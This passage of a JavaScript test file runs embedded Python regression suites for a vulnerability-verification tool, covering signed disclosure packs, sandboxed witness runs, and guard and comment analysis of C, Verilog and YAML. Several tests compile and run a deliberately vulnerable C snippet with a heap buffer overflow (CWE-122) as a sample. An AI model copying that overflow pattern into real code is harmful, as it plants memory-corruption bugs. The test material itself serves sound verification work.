    p_fifo_cli = subprocess.run([sys.executable, "-B", "-m", "vericull.cli", "scan", str(fifo_dir), "--json"], capture_output=True, text=True, timeout=5.0)
    fifo_rep = json.loads(p_fifo_cli.stdout)
    res["r4_m6_fifo_skipped_and_refused"] = fifo_direct_refused and p_fifo_cli.returncode == 3 and (not fifo_rep["scan_complete"]) and fifo_rep["files_skipped"] >= 1

    # R4-M7 & R4-L4: Pre-auth budget + early pin check + metadata symlink parity
    bundle = json.load(open("public/data/forensic-dossiers.json"))
    vuln_c = '#include <stdlib.h>\\n#include <string.h>\\nint main(void){ char *p=malloc(4); memcpy(p,"12345678",8); free(p); return 0; }\\n'
    w_pk = EW.run_c_witness(vuln_c, runs=5, seed32=seed, pub_hex=pub)
    rec_pk = {
        "case_id": "R4-PK", "file_path": "v.c", "vuln_class": "CWE-122", "source_snippet": vuln_c,
        "claims": [{"needle": 'memcpy(p,"12345678",8);', "span_start": 0, "span_end": 0, "must_be_absent": 0}],
        "repro_passes": 0, "repro_attempts": 0, "has_static_invariant": 0, "stage_mask": 0,
        "telemetry": {"severity": "high", "confidence": 0.9, "sanitizer_log": "ASan", "witness_log": "w", "analysis_text": "pk"},
    }
    rcpt_pk = EW.issue_v5_receipt_with_witness(rec_pk, bundle["router_model"], bundle["pattern_catalog"], w_pk, witness_pubkey_hex=pub, receipt_seed32=seed, receipt_pub_hex=pub)
    pdir = td / "pack_r4"
    PACK.build_cve_disclosure_pack(rcpt_pk, receipt_pubkey_hex=pub, out_dir=pdir, advisory_id="R4-PACK", witness=w_pk, pack_seed32=seed, pack_pub_hex=pub)

    # M7a: Wrong --pack-sha256 pin fails BEFORE reading member (even if member is unreadable!)
    adv_p = pdir / "ADVISORY.md"
    os.chmod(adv_p, 0o000)
    try:
        ok_pin, rc_pin, msg_pin, _ = PACK.verify_cve_disclosure_pack(pdir, expected_pack_sha256="0"*64)
        res["r4_m7_early_pin_before_members"] = (not ok_pin) and rc_pin == 1 and ("--pack-sha256 pin mismatch" in msg_pin)
    finally:
        os.chmod(adv_p, 0o644)

    # M7b: Oversized manifest rejected before JSON parse
    big_dir = td / "pack_big"
    big_dir.mkdir()
    (big_dir / "bundle-manifest.json").write_bytes(b"{" + b" " * (PACK.MAX_MANIFEST_BYTES + 16) + b"}")
    ok_big, rc_big, msg_big, _ = PACK.verify_cve_disclosure_pack(big_dir, expected_pack_sha256="0"*64)
    res["r4_m7_oversized_manifest_refused"] = (not ok_big) and rc_big == 1 and ("exceeds byte budget" in msg_big)

    # L4: Symlinked SHA256SUMS.txt rejected by BOTH installed and standalone verifiers
    ext_sums = td / "ext_sums.txt"
    sums_p = pdir / "SHA256SUMS.txt"
    ext_sums.write_bytes(sums_p.read_bytes())
    sums_p.unlink()
    os.symlink(ext_sums, sums_p)
    ok_sym_i, rc_sym_i, _, _ = PACK.verify_cve_disclosure_pack(pdir, expected_pubkey_hex=pub)
    p_sym_s = subprocess.run([sys.executable, "-I", str(pdir / "verify_bundle.py"), "--pubkey", pub], capture_output=True, text=True)
    res["r4_l4_symlink_sums_both_rejected"] = (not ok_sym_i) and rc_sym_i == 1 and p_sym_s.returncode == 1

    # R4-L1: C splice inside function opening preserves physical line 2 for strcpy
    l1_c = td / "splice_in.c"
    l1_c.write_text("void f(char *x, char *y) { \\\\\\nstrcpy(x, y); }\\n", encoding="utf-8")
    l1_find = SEM.scan_file_semantic(l1_c)["findings"]
    res["r4_l1_splice_line_2"] = len(l1_find) >= 1 and l1_find[0]["line"] == 2

    # R4-L2: YAML block scalar indicator order '- >2-' preserves '# literal_seq_2'
    l2_y = "items:\\n  - >2-\\n    # literal_seq_2\\n"
    res["r4_l2_yaml_digit_before_chomp"] = SEM.analyze_semantic(l2_y, [{"needle":"# literal_seq_2","must_be_absent":0}], lang="yaml")["all_claims_satisfied"]

    # R4-L3: One-shot PermissionError on ONLY the first os.killpg call fails closed in BOTH exec_witness and semantic
    real_killpg = os.killpg
    cnt_ew = {"n": 0}
    def oneshot_ew(pgid, sig):
        cnt_ew["n"] += 1
        if cnt_ew["n"] == 1:
            raise PermissionError(errno.EPERM, "one-shot")
        return real_killpg(pgid, sig)
    ew_l3 = False
    with mock.patch("os.killpg", side_effect=oneshot_ew):
        try:
            EW.run_command_witness(["/usr/bin/true"], runs=1, seed32=seed, pub_hex=pub)
        except EW.WitnessError as exc:
            ew_l3 = "WITNESS_E_CLEANUP" in str(exc)

    cnt_sem = {"n": 0}
    def oneshot_sem(pgid, sig):
        cnt_sem["n"] += 1
        if cnt_sem["n"] == 1:
            raise PermissionError(errno.EPERM, "one-shot")
        return real_killpg(pgid, sig)
    sem_l3 = False
    with mock.patch("os.killpg", side_effect=oneshot_sem):
        try:
            SEM.analyze_semantic("int x = 1;\\n", [], lang="c")
        except SEM.SemanticError as exc:
            sem_l3 = "SEMANTIC_E_CLEANUP" in str(exc)
    res["r4_l3_oneshot_eperm_both_refused"] = ew_l3 and sem_l3

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `R4 regression failed: ${k}`);
  }
});

test("Phase 18 Review R5 regression suite (R5-H1, R5-H2, R5-M1..M6, R5-L1..L4)", () => {
  const out = JSON.parse(py(`
import errno, hashlib, json, os, tempfile
from pathlib import Path
from unittest import mock
from vericull import core as K
from vericull import semantic as SEM
from vericull import exec_witness as EW
from vericull import cve_pack as PACK

seed = hashlib.sha256(b"p18-r5-reg-seed").digest()
pub = K.ed25519_pubkey_from_seed(seed).hex()
res = {}

with tempfile.TemporaryDirectory(prefix="vc_r5_reg_") as td_s:
    td = Path(td_s)

    # R5-H1: Fault-injected helper that exits 1 BEFORE posix_spawn must NEVER yield target_started=True or S3!
    with mock.patch.object(EW, "verify_sandbox_zero_egress", return_value={"zero_egress_verified": True}), mock.patch.object(EW, "_EXEC_HELPER_PY", "import os\\nos._exit(1)\\n"):
        w_h1 = EW.run_command_witness(["/usr/bin/true"], runs=1, seed32=seed, pub_hex=pub)
        tr_h1 = w_h1["run_transcripts"][0]
        res["r5_h1_helper_death_refused"] = (
            (not tr_h1["target_started"]) and tr_h1["infra_error"] and (not tr_h1["reproduced_fault"])
            and tr_h1["stage_level"] == 0 and w_h1["fault_passes"] == 0
        )

    # R5-H2: Honest narrowed s4_attribution_model field verified bidirectionally
    vuln_c = '#include <stdlib.h>\\n#include <string.h>\\nint main(void){ char *p=malloc(4); memcpy(p,"12345678",8); free(p); return 0; }\\n'
    w_s4 = EW.run_c_witness(vuln_c, runs=1, seed32=seed, pub_hex=pub)
    bad_m = {k: w_s4[k] for k in EW._WITNESS_PAYLOAD_FIELDS}
    bad_m["s4_attribution_model"] = "none"
    err_m, _, _, _ = EW.validate_witness_payload(bad_m)
    w_true = EW.run_command_witness(["/usr/bin/true"], runs=1, seed32=seed, pub_hex=pub)
    res["r5_h2_s4_attribution_model"] = (
        w_s4["s4_attribution_model"] == "in_process_sanitizer_callback_differential"
        and w_true["s4_attribution_model"] == "none"
        and bool(err_m)
    )

    # R5-M1: Plain and sanitized builds observe identical __FILE__ (/vc_build/harness.c)
    file_c = '#include <stdio.h>\\n#include <string.h>\\nint main(void){ puts(__FILE__); return strcmp(__FILE__, "/vc_build/harness.c") == 0 ? 0 : 7; }\\n'
    w_m1 = EW.run_c_witness(file_c, patch_source=file_c, runs=1, seed32=seed, pub_hex=pub)
    res["r5_m1_file_macro_normalized"] = (
        w_m1["fault_passes"] == 0
        and w_m1["run_transcripts"][0]["stdout_sha256"] == w_m1["patch_transcripts"][0]["stdout_sha256"]
        and w_m1["run_transcripts"][0]["stdout_bytes"] == len(b"/vc_build/harness.c\\n")
    )

    # R5-M2: Measured and patch trials observe identical FD 19 open status
    fd19_c = '#include <stdio.h>\\n#include <sys/stat.h>\\nint main(void){ struct stat st; puts(fstat(19, &st) == 0 ? "open" : "closed"); return 0; }\\n'
    w_m2 = EW.run_c_witness(fd19_c, patch_source=fd19_c, runs=1, seed32=seed, pub_hex=pub)
    res["r5_m2_patch_fd19_parity"] = (
        w_m2["run_transcripts"][0]["stdout_bytes"] == w_m2["patch_transcripts"][0]["stdout_bytes"]
        and w_m2["run_transcripts"][0]["stdout_sha256"] == w_m2["patch_transcripts"][0]["stdout_sha256"]
    )

    # R5-M3: goto to sink AND nested conditional return MUST NOT prove guard dominance
    cl_m3 = [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d >= 0 && d < 10", "must_be_absent": 1}]
    goto_c = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(!ok(d)) goto done; done: note(d); }\\n"
    nest_c = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d, int other){ if(!ok(d)){ if(other) return; } note(d); }\\n"
    res["r5_m3_goto_and_nested_refused"] = (
        (not SEM.analyze_semantic(goto_c, cl_m3, lang="c")["interprocedural"]["guard_proven"])
        and (not SEM.analyze_semantic(nest_c, cl_m3, lang="c")["interprocedural"]["guard_proven"])
    )

    # R5-M4: Verilog based literal 1'b0 does NOT break subsequent comment masking before generate pruning
    m4_v = "module m;\\nwire v = 1'b0;\\n// generate if (0) begin\\nwire flag;\\n// end endgenerate\\nendmodule\\n"
    res["r5_m4_verilog_based_lit_comment_safe"] = SEM.analyze_semantic(m4_v, [{"needle": "wire flag;", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

    # R5-M5: Assignment context 4'hf + 4'h1 does NOT falsely fold to 4'h0
    m5_v = "module m; wire [7:0] y = 4'hf + 4'h1; endmodule\\n"
    res["r5_m5_assign_ctx_no_false_fold"] = not SEM.analyze_semantic(m5_v, [{"needle": "4'h0", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

    # R5-M6: Spliced multi-char C operator return +\\n+i; preserves ++i token (never turns into + +)
    m6_c = "int f(int i){ return +\\\\\\n+i; }\\n"
    r_m6 = SEM.analyze_semantic(m6_c, [{"needle": "++i", "must_be_absent": 0}], lang="c")
    res["r5_m6_splice_preserves_plusplus"] = r_m6["all_claims_satisfied"]

    # R5-L1: Bidirectional infra_error invariant rejects infra_error=True on clean /usr/bin/true transcript
    bad_inf = {k: w_true[k] for k in EW._WITNESS_PAYLOAD_FIELDS}
    bad_inf["run_transcripts"] = [dict(w_true["run_transcripts"][0], infra_error=True)]
    err_inf, _, _, _ = EW.validate_witness_payload(bad_inf)
    res["r5_l1_bidirectional_infra_invariant"] = bool(err_inf)

    # R5-L2: YAML explicit indentation key: |2- terminates block at 1-space indent so # outside is masked
    l2_y = "key: |2-\\n  data\\n # outside\\n"
    res["r5_l2_yaml_explicit_indent"] = (
        SEM.analyze_semantic(l2_y, [{"needle": "data", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
        and not SEM.analyze_semantic(l2_y, [{"needle": "# outside", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
    )

    # R5-L3: One-shot PermissionError on FIRST os.killpg during timeout abort surfaces as CLEANUP error in BOTH runners
    real_killpg = os.killpg
    c_ew = {"n": 0}
    def os_ew_to(pgid, sig):
        c_ew["n"] += 1
        if c_ew["n"] == 1:
            raise PermissionError(errno.EPERM, "abort-one-shot")
        return real_killpg(pgid, sig)
    ew_to_cleanup = False
    with mock.patch("os.killpg", side_effect=os_ew_to):
        try:
            EW.run_command_witness(["/bin/sleep", "2"], runs=1, timeout_s=0.15, seed32=seed, pub_hex=pub)
        except EW.WitnessError as exc:
            ew_to_cleanup = "WITNESS_E_CLEANUP" in str(exc)

    c_sem = {"n": 0}
    def os_sem_to(pgid, sig):
        c_sem["n"] += 1
        if c_sem["n"] == 1:
            raise PermissionError(errno.EPERM, "abort-one-shot")
        return real_killpg(pgid, sig)
    sem_to_cleanup = False
    with mock.patch("os.killpg", side_effect=os_sem_to):
        try:
            SEM._run_bounded_subprocess(["/bin/sleep", "2"], cwd=td_s, input_bytes=b"", timeout_s=0.15, max_stdout=4096)
        except SEM.SemanticError as exc:
            sem_to_cleanup = "SEMANTIC_E_CLEANUP" in str(exc)
    res["r5_l3_abort_oneshot_eperm_both"] = ew_to_cleanup and sem_to_cleanup

    # R5-L4: Pack builder refuses oversized manifest BEFORE publishing pack directory
    bundle = json.load(open("public/data/forensic-dossiers.json"))
    rec_l4 = {
        "case_id": "R5-L4", "file_path": "v.c", "vuln_class": "CWE-122", "source_snippet": vuln_c,
        "claims": [{"needle": 'memcpy(p,"12345678",8);', "span_start": 0, "span_end": 0, "must_be_absent": 0}],
        "repro_passes": 0, "repro_attempts": 0, "has_static_invariant": 0, "stage_mask": 0,
        "telemetry": {"severity": "high", "confidence": 0.9, "sanitizer_log": "ASan", "witness_log": "w", "analysis_text": "l4"},
    }
    rcpt_l4 = EW.issue_v5_receipt_with_witness(rec_l4, bundle["router_model"], bundle["pattern_catalog"], w_s4, witness_pubkey_hex=pub, receipt_seed32=seed, receipt_pub_hex=pub)
    oversize_dir = td / "oversize_pack"
    l4_refused = False
    try:
        PACK.build_cve_disclosure_pack(rcpt_l4, receipt_pubkey_hex=pub, out_dir=oversize_dir, advisory_id="R5-L4", title="A" * PACK.MAX_MANIFEST_BYTES)
    except PACK.CvePackError:
        l4_refused = not oversize_dir.exists()
    res["r5_l4_builder_refuses_oversized_manifest"] = l4_refused

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `R5 regression failed: ${k}`);
  }
});

test("Phase 18 Review R6 regression suite (R6-M1..M5, R6-L1..L2)", () => {
  const out = JSON.parse(py(`
import hashlib, json
from vericull import core as K
from vericull import semantic as SEM
from vericull import exec_witness as EW

seed = hashlib.sha256(b"p18-r6-reg-seed").digest()
pub = K.ed25519_pubkey_from_seed(seed).hex()
res = {}

# R6-M1: Conditionally executed guard in enclosing branch does NOT dominate sink
cl_m1 = [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d >= 0 && d < 10", "must_be_absent": 1}]
cond_branch_c = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d, int enabled){ if(enabled){ if(!ok(d)) return; } note(d); }\\n"
unbraced_c = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d, int enabled){ if(enabled) if(!ok(d)) return; note(d); }\\n"
res["r6_m1_conditional_guard_refused"] = (
    (not SEM.analyze_semantic(cond_branch_c, cl_m1, lang="c")["interprocedural"]["guard_proven"])
    and (not SEM.analyze_semantic(unbraced_c, cl_m1, lang="c")["interprocedural"]["guard_proven"])
)

# R6-M2: Concat operand with wider enclosing OR evaluates to 9'h110 (NOT 9'h100!)
m2_v = "module m; wire [8:0] y = {1'b1, ((4'hf + 4'h1) | 8'h00)}; endmodule\\n"
r_m2 = SEM.analyze_semantic(m2_v, [{"needle": "9'h110", "must_be_absent": 0}, {"needle": "9'h100", "must_be_absent": 1}], lang="verilog")
res["r6_m2_concat_wider_or_9h110"] = r_m2["all_claims_satisfied"]

# R6-M3: Verilog escaped identifier with // does NOT trigger comment masking
m3_v = "module m; wire \\\\a//b ; wire live; endmodule\\n"
res["r6_m3_escaped_ident_survives"] = SEM.analyze_semantic(m3_v, [{"needle": "wire live;", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

# R6-M4: Verilog string literal containing "generate if (0) begin" does NOT prune live code
m4_v = 'module m; initial $display("generate if (0) begin"); wire live; initial $display("end endgenerate"); endmodule\\n'
res["r6_m4_string_generate_no_prune"] = SEM.analyze_semantic(m4_v, [{"needle": "wire live;", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

# R6-M5: Consecutive C line splices return +\\n\\n+i; preserve ++i token
m5_c = "int f(int i){ return +\\\\\\n\\\\\\n+i; }\\n"
res["r6_m5_double_splice_plusplus"] = SEM.analyze_semantic(m5_c, [{"needle": "++i", "must_be_absent": 0}], lang="c")["all_claims_satisfied"]

# R6-L1: Compact mapping in YAML sequence "- key: |2-" measures explicit indent from key column
l1_y = "- key: |2-\\n    data\\n  # outside\\n"
res["r6_l1_yaml_seq_map_explicit_indent"] = (
    SEM.analyze_semantic(l1_y, [{"needle": "data", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
    and not SEM.analyze_semantic(l1_y, [{"needle": "# outside", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
)

# R6-L2: Validator rejects S4 patch transcript even when patch_faults=1 and s4_attribution_model="none"
clean_c = "int main(void){ return 0; }\\n"
w_c = EW.run_c_witness(clean_c, patch_source=clean_c, runs=1, seed32=seed, pub_hex=pub)
bad_p = {k: w_c[k] for k in EW._WITNESS_PAYLOAD_FIELDS}
bad_p["patch_faults"] = 1
bad_p["patch_transcripts"] = [dict(
    w_c["patch_transcripts"][0],
    exit_code=77, reproduced_fault=True, sanitizer_attributed=True,
    sanitizer_kind="ASan", fault_class="heap-buffer-overflow", stage_level=4,
)]
err_l2, _, _, _ = EW.validate_witness_payload(bad_p)
res["r6_l2_patch_s4_rejected"] = bool(err_l2)

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `R6 regression failed: ${k}`);
  }
});

test("Phase 18 Review R7 regression suite (R7-M1..M6, R7-L1..L2)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}

# R7-M1 / R8-L4: Discriminating switch dispatch controls (with intervening ';' so statement-boundary check passes) for BOTH early-exit and enclosing-if forms!
cl_m1 = [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d >= 0 && d < 10", "must_be_absent": 1}]
sw_early_c = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d, int mode){ switch(mode){ case 1: ; if(!ok(d)) return; default: note(d); } }\\n"
sw_encl_c = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d, int mode){ switch(mode){ case 1: ; if(ok(d)){ default: note(d); } } }\\n"
res["r7_m1_switch_dispatch_refused"] = (
    (not SEM.analyze_semantic(sw_early_c, cl_m1, lang="c")["interprocedural"]["guard_proven"])
    and (not SEM.analyze_semantic(sw_encl_c, cl_m1, lang="c")["interprocedural"]["guard_proven"])
)

# R7-M2: Signed concat operands ({1'b1, (4'shf + 8'sh00)}) MUST NOT zero-extend to false 9'h10f
m2_v = "module m; wire [8:0] y = {1'b1, (4'shf + 8'sh00)}; endmodule\\n"
res["r7_m2_signed_concat_no_zero_ext"] = not SEM.analyze_semantic(m2_v, [{"needle": "9'h10f", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

# R7-M3: Unary logical NOT {!1'b1} evaluates {1'b1, !1'b1} to 2'h2 (NOT 2'h3!)
m3_v = "module m; wire [1:0] y = {1'b1, !1'b1}; endmodule\\n"
r_m3 = SEM.analyze_semantic(m3_v, [{"needle": "2'h2", "must_be_absent": 0}, {"needle": "2'h3", "must_be_absent": 1}], lang="verilog")
res["r7_m3_unary_not_2h2"] = r_m3["all_claims_satisfied"]

# R7-M4: Partial concat parse ({1'b1, 4'd3 * 4'd2}) MUST NOT emit false prefix constant 5'h13
m4_v = "module m; wire [4:0] y = {1'b1, 4'd3 * 4'd2}; endmodule\\n"
res["r7_m4_partial_concat_refused"] = not SEM.analyze_semantic(m4_v, [{"needle": "5'h13", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

# R7-M5: Verilog identifier mark$end inside generate if (0) does NOT split block; dead decl is pruned!
m5_v = "module m;\\ngenerate if (0) begin : dead\\n  wire mark$end;\\n  wire hidden_dead;\\nend endgenerate\\nendmodule\\n"
res["r7_m5_dollar_ident_pruned"] = not SEM.analyze_semantic(m5_v, [{"needle": "wire hidden_dead;", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

# R7-M6: Linear O(N) splice repair on 2000 consecutive splices completes cleanly & preserves ++i
m6_c = "int f(int i){ return +" + ("\\\\\\n" * 2000) + "+i; }\\n"
res["r7_m6_linear_splice_2000"] = SEM.analyze_semantic(m6_c, [{"needle": "++i", "must_be_absent": 0}], lang="c")["all_claims_satisfied"]

# R7-L1: Quoted key containing colon in compact sequence mapping (- "a:b": |2-) measures indent from key col
l1_y = '- "a:b": |2-\\n    data\\n  # outside\\n'
res["r7_l1_yaml_quoted_key_colon"] = (
    SEM.analyze_semantic(l1_y, [{"needle": "data", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
    and not SEM.analyze_semantic(l1_y, [{"needle": "# outside", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
)

# R7-L2: Multiline double-quoted YAML scalar preserves # second on continuation line
l2_y = 'val: "first\\n # second"\\n'
res["r7_l2_yaml_multiline_quoted"] = SEM.analyze_semantic(l2_y, [{"needle": "# second", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `R7 regression failed: ${k}`);
  }
});

test("Phase 18 Review R8 regression suite (R8-M1..M6, R8-L1..L4)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
cl = [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d >= 0 && d < 10", "must_be_absent": 1}]

# R8-M1: Jump to labeled statement after unbraced if header MUST NOT grant guard_proven (both forms)
m1_early = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d, int bypass){ if(bypass) goto target; if(!ok(d)) return; if(1) target: note(d); }\\n"
m1_encl = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d, int bypass){ if(bypass) goto target; if(ok(d)){ if(1) target: note(d); } }\\n"
res["r8_m1_goto_unbraced_label_refused"] = (
    (not SEM.analyze_semantic(m1_early, cl, lang="c")["interprocedural"]["guard_proven"])
    and (not SEM.analyze_semantic(m1_encl, cl, lang="c")["interprocedural"]["guard_proven"])
)

# R8-M2: Checking constant ok(1) MUST NOT satisfy guard for variable d
m2_c = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(!ok(1)) return; note(d); }\\n"
res["r8_m2_constant_arg_refused"] = not SEM.analyze_semantic(m2_c, cl, lang="c")["interprocedural"]["guard_proven"]

# R8-M3: Reassignment of checked variable d before sink invalidates guard
m3_early = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(!ok(d)) return; d = 20; note(d); }\\n"
m3_encl = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(ok(d)){ d = 20; note(d); } }\\n"
res["r8_m3_reassignment_invalidates_guard"] = (
    (not SEM.analyze_semantic(m3_early, cl, lang="c")["interprocedural"]["guard_proven"])
    and (not SEM.analyze_semantic(m3_encl, cl, lang="c")["interprocedural"]["guard_proven"])
)

# R8-M4: Incomplete RHS parse (4'd2 | 4'd1 * 4'd4) MUST NOT publish prefix constant 4'h3
m4_v = "module m; wire [3:0] y = 4'd2 | 4'd1 * 4'd4; endmodule\\n"
res["r8_m4_incomplete_rhs_no_false_const"] = not SEM.analyze_semantic(m4_v, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

# R8-M5: Verilog $display string with assignment-like text MUST NOT be evaluated as arithmetic
m5_v = 'module m; initial $display("y = {1\\'b1, !1\\'b1};"); endmodule\\n'
res["r8_m5_display_string_not_evaluated"] = not SEM.analyze_semantic(m5_v, [{"needle": "2'h2", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

# R8-M6: Missing inner ')' inside concat ({1'b1, (4'd3}) MUST NOT publish 5'h13
m6_v = "module m; wire [4:0] y = {1'b1, (4'd3}; endmodule\\n"
res["r8_m6_missing_rparen_in_concat_refused"] = not SEM.analyze_semantic(m6_v, [{"needle": "5'h13", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

# R8-L1: Plain YAML apostrophe (name: don't stop) MUST NOT open single-quoted scalar across lines
l1_y = "name: don't stop\\n# outside\\n"
res["r8_l1_yaml_plain_apostrophe"] = (
    SEM.analyze_semantic(l1_y, [{"needle": "don't stop", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
    and not SEM.analyze_semantic(l1_y, [{"needle": "# outside", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
)

# R8-L2: Root YAML block scalar preserves indented # payload
l2_y = "|\\n  # payload\\n"
res["r8_l2_yaml_root_block_scalar"] = SEM.analyze_semantic(l2_y, [{"needle": "# payload", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]

# R8-L3: Spliced forbidden host builtin is stripped & recorded after rejoining
l3_san, l3_stripped = SEM._sanitize_c_directives("const char *p = __FI\\\\\\nLE__;\\n")
res["r8_l3_spliced_host_builtin_stripped"] = ("__FILE__" not in l3_san) and any("host_builtin" in s for s in l3_stripped)

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `R8 regression failed: ${k}`);
  }
});

test("Phase 18 Review R9 regression suite (R9-M1..M5, R9-L1..L3)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
cl = [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d >= 0 && d < 10", "must_be_absent": 1}]

# R9-M1: Compound argument ok(d - d) MUST NOT prove guard for d
m1_c = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(!ok(d - d)) return; note(d); }\\n"
res["r9_m1_compound_arg_refused"] = not SEM.analyze_semantic(m1_c, cl, lang="c")["interprocedural"]["guard_proven"]

# R9-M2: Parenthesized lvalue reassignment (d) = 20; invalidates guard
m2_c = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(!ok(d)) return; (d) = 20; note(d); }\\n"
res["r9_m2_paren_lvalue_refused"] = not SEM.analyze_semantic(m2_c, cl, lang="c")["interprocedural"]["guard_proven"]

# R9-M3: Loop-carried write after sink invalidates pre-loop guard
m3_c = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(!ok(d)) return; for(int i=0;i<2;i++){ note(d); d = 20; } }\\n"
res["r9_m3_loop_carried_write_refused"] = not SEM.analyze_semantic(m3_c, cl, lang="c")["interprocedural"]["guard_proven"]

# R9-M4: Malformed trailing-operator RHS ((4'd2 | 4'd1) +) MUST NOT emit 4'h3
m4_v = "module m; wire [3:0] y = (4'd2 | 4'd1) +; endmodule\\n"
res["r9_m4_eof_rhs_refused"] = not SEM.analyze_semantic(m4_v, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

# R9-M5: Relational <= in for-loop header (i <= 4'd1 | 4'd2) MUST NOT be parsed as assignment RHS 4'h3
m5_v = "module m; integer i; initial for(i = 0; i <= 4'd1 | 4'd2; i = i + 1) $display(i); endmodule\\n"
res["r9_m5_for_rel_le_not_assign"] = not SEM.analyze_semantic(m5_v, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]

# R9-L1: Quote after whitespace inside plain YAML scalar (name: press " now) does NOT open quoted scalar
l1_y = 'name: press " now\\n# outside\\n'
res["r9_l1_yaml_plain_mid_quote"] = (
    SEM.analyze_semantic(l1_y, [{"needle": 'press " now', "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
    and not SEM.analyze_semantic(l1_y, [{"needle": "# outside", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
)

# R9-L2: Empty root | block terminated by --- at column 0 masks subsequent # outside
l2_y = "|\\n---\\n# outside\\n"
res["r9_l2_yaml_root_block_doc_marker"] = not SEM.analyze_semantic(l2_y, [{"needle": "# outside", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]

# R9-L3: Spliced ordinary identifier my\\n__FILE__ is NOT corrupted into my0 (preserves Phase-2 splice verbatim)
l3_san, l3_stripped = SEM._sanitize_c_directives("int my\\\\\\n__FILE__ = 1;\\n")
res["r9_l3_spliced_ident_not_corrupted"] = (
    ("my__FILE__" in l3_san.replace("\\\\\\n", ""))
    and (len(l3_stripped) == 0)
    and SEM.analyze_semantic("int my\\\\\\n__FILE__ = 1;\\n", [{"needle": "my__FILE__", "must_be_absent": 0}], lang="c")["all_claims_satisfied"]
)

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `R9 regression failed: ${k}`);
  }
});

test("Phase 18 Review R10 regression suite (R10-M1..M5, R10-L1..L3)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
cl = [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d >= 0 && d < 10", "must_be_absent": 1}]

# R10-M1: Guarding a.x MUST NOT satisfy guard for sibling field a.y (exact access paths!)
cl_ay = [{"needle": "note(a.y);", "must_be_absent": 0}, {"needle": "a.y >= 0 && a.y < 10", "must_be_absent": 1}]
cl_ax = [{"needle": "note(a.x);", "must_be_absent": 0}, {"needle": "a.x >= 0 && a.x < 10", "must_be_absent": 1}]
m1_bad = "void note(int);\\nstruct S { int x; int y; };\\nstatic int ok(int v){ return v >= 0 && v < 10; }\\nvoid f(struct S a){ if(!ok(a.x)) return; note(a.y); }\\n"
m1_ok = "void note(int);\\nstruct S { int x; int y; };\\nstatic int ok(int v){ return v >= 0 && v < 10; }\\nvoid f(struct S a){ if(!ok(a.x)) return; note(a.x); }\\n"
res["r10_m1_distinct_fields_refused"] = (
    (not SEM.analyze_semantic(m1_bad, cl_ay, lang="c")["interprocedural"]["guard_proven"])
    and SEM.analyze_semantic(m1_ok, cl_ax, lang="c")["interprocedural"]["guard_proven"]
)

# R10-M2: Existing alias pointer before guard (*p = 20) + pointer-member alias + shadowing ALL refused
m2_alias = "void note(int);\\nstatic int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ int *p = &d; if(!ok(d)) return; *p = 20; note(d); }\\n"
